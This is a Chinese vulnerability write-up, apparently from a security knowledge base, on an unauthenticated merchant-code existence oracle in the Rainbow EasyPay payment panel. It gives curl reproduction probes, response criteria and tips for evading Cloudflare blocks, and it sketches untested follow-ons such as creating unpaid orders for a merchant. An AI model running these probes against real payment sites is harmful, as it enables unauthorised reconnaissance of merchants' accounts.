# 彩虹易支付 paypage/index.php?ucode= 零鉴权码牌存在性 oracle

## 0. 一句话结论

`/paypage/index.php` 只设 `$is_defend = true`。该变量在框架层只做一件事：

```php
// includes/common.php L42-44
if($is_defend){ include_once(SYSTEM_ROOT."txprotect.php"); }
```

—— 加载商业防护模块，**不产生任何鉴权**。全文件不读 `$islogin2`、不调 `checkRefererHost()`、不做 `md5(SYS_KEY...)` 签名比对，因此任何未认证访问者都可凭 `?ucode=` 直接触发数据库查询：

```php
// paypage/index.php L1-8
<?php
$is_defend = true;                 // 只 include txprotect.php，不是鉴权
include("./inc.php");
if(isset($_GET['ucode'])){
    $code=trim($_GET['ucode']);
    if(!preg_match('/^[a-zA-Z0-9]{1,32}$/',$code)) showerror('参数错误');
    $uid = $DB->findColumn('onecode', 'uid', ['code' => $code]);   // L7 查 pre_onecode
    if(!$uid) showerror('当前码牌未绑定商户<br/>码牌编号：'.$code.'<br/>...');
}
$userrow = $DB->getRow("SELECT ...,`username`,`channelinfo`,`codename` FROM `pre_user` WHERE `uid`='{$uid}' LIMIT 1");  // L18
$_SESSION['paypage_uid'] = $uid;                                    // L43
$csrf_token = md5(mt_rand(0,999).time()); $_SESSION['paypage_token'] = $csrf_token;  // L152
```

三档响应稳定可分：无参「参数不完整」/ 非法字符「参数错误」/ 未绑定「当前码牌未绑定商户」+ 码牌编号原样回显 + bind 链接。线上正控三档全命中，证明 `pre_onecode` 查询真实执行。

## 1. 前置条件

- 目标为彩虹易支付（epay / maajiko-Epay 系）PHP 面板，`/paypage/index.php` 可达。
- 零 Cookie / 零会话 / 零 Referer / 零签名。
- 通道铁律：`curl -sk --noproxy '*'` 直连（走平台/本机代理会 TLS EOF 或改写响应体 = 全阴性假结论）；桌面 Chrome UA；串行 ≥2s。
- 无需任何账号、不需要真实码牌（3 发正控即可定性）。

## 2. 复现步骤（3 发正控）

```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 无参：证明文件真实部署
curl -sSk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/paypage/index.php"
# 期望 200 / ~2439B / <h2 class="weui-msg__title">参数不完整</h2>

# ② 非法字符：证明 L6 正则分支可达
curl -sSk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/paypage/index.php?ucode=a%3Cb"
# 期望 200 / ~2436B / <h2 class="weui-msg__title">参数错误</h2>

# ③ 必然未绑定的合法 code：证明 L7 的 pre_onecode 查询真实执行（DB 真值而非固定文案）
curl -sSk --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/paypage/index.php?ucode=zzzz9999"
# 期望 200 / ~2605B / 当前码牌未绑定商户
#   正文含「码牌编号：zzzz9999」与 /user/onecode.php?bind=zzzz9999
```

三档响应体长度互不相同（2439 / 2436 / 2605），可作无回显依赖的长度判据；响应头无 401/403、无鉴权重定向。

## 3. 判据速查

| 输入 | 状态/体积 | 关键文案 | 结论 |
|---|---|---|---|
| 无参 | 200 / ~2439B | 参数不完整 | 文件真实部署（正控 A） |
| `ucode=a<b` | 200 / ~2436B | 参数错误 | L6 正则分支可达（正控 B） |
| `ucode=zzzz9999` | 200 / ~2605B | 当前码牌未绑定商户 + 回显 code + `/user/onecode.php?bind=` | pre_onecode 查询真实执行（决定性） |
| `ucode=<真实已绑定码牌>` | 200 | 「向商户付款」页，`<td class="selTitle">` 回显 codename（username 回退） | 命中档（需真实码牌样本） |

框架层自证：`includes/member.php` 只从 cookie 解 `$islogin/$islogin2` —— 无 cookie 即两者皆空，页面仍正常渲染 ⇒ 无会话守卫。
`PdoHelper.php` 的 `findColumn` → `_select` → `getColumn`，`$stmt` 为 false 时返回 `false`，故 `if(!$uid)` 是数据库真值分支。

## 4. 能力边界（不超卖）

- 只回显 `codename` / `username`（`codename` 优先、`username` 回退）；L18 SELECT 列表里的 `money`/`deposit` **不在页面渲染中使用**，不能主张余额泄露。
- 不读订单、不读金额、不改数据；L43 的 `$_SESSION` 写入是验证者自身会话。
- L8 的 `$code` 未 `htmlspecialchars` 直接拼进 HTML，但 L6 正则 `^[a-zA-Z0-9]{1,32}$` 锁死字符集，`<`/`>`/引号/空格全部被拒，该反射面在本文件内不可利用。
- 命中档后续在源码上成立但**本轮未实测**（按 inferred 记账）：`?ucode=<code>&type=<alipay|wxpay|qqpay|bank>` 走 `\lib\Channel::submit($type,$uid,$userrow['gid'])` 返回该商户可用支付通道，`rate`/`paymax`/`paymin` 写入验证者自己的 session（L56-61）；`paypage/ajax.php` 的建单门只校验 `paypage_token`（L14，明文回显在页面）+ `paypage_uid`（L15，L43 已注入）+ 可伪造的同域 Referer，理论上可替该商户建 `status=0` 未支付单 —— 但**建单也需真实码牌 code，且未支付单不产生资金、不触达余额/提现/下发链路**。
- **禁止穷举**：`ucode` 空间为 `[a-zA-Z0-9]{1,32}`，遍历属凭据强度验证 / DoS 红线。真实码牌只能从商户后台、`user/ajax2.php` 的 `code_url` 或页面 HTML 中获取。

## 5. 失败常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 404 或自定义 404 页 | 该实例未部署 `paypage/index.php`；同族常见「未部署路径 200/2020B」自定义兜底，先标定基线，不要只看状态码 |
| 200 但为登录页 / 首页 | 被前置跳转或 CF 挑战页拦截；检查响应头与页面指纹，换出口 |
| 三档文案完全一样 | 打到的是静态兜底页；核对 `<title>错误提示</title>` 与 `weui-msg` 结构 |
| 走代理 000 / TLS EOF | 必须 `--noproxy '*'` 直连；本族目标走代理是最常见假阴性 |
| 想把 ucode 拿去撞真实码牌 | 禁止枚举；只做点值验证，且先拿真实样本 |

## 6. 同根因条目（同一目录漏加鉴权，判据各不相同）

- `paypage/success.php?trade_no=` 订单存在性 + 支付状态 oracle —— kb#28229
- `paypage/wxtrans.php` 零鉴权读 transfer/settle —— kb#27992
- 根目录 `cashier.php?trade_no=` 全字段读单 —— kb#28152
- 根目录 `gold.php?out_trade_no=` 三档存在性 + 金额 —— kb#28127
- 根目录 `submit2.php?typeid=2` 二态 oracle —— kb#28013

本条是 **`paypage/index.php` 的 ucode/pre_onecode 独立入口**，参数、查询表、响应文案均与上述条目不同。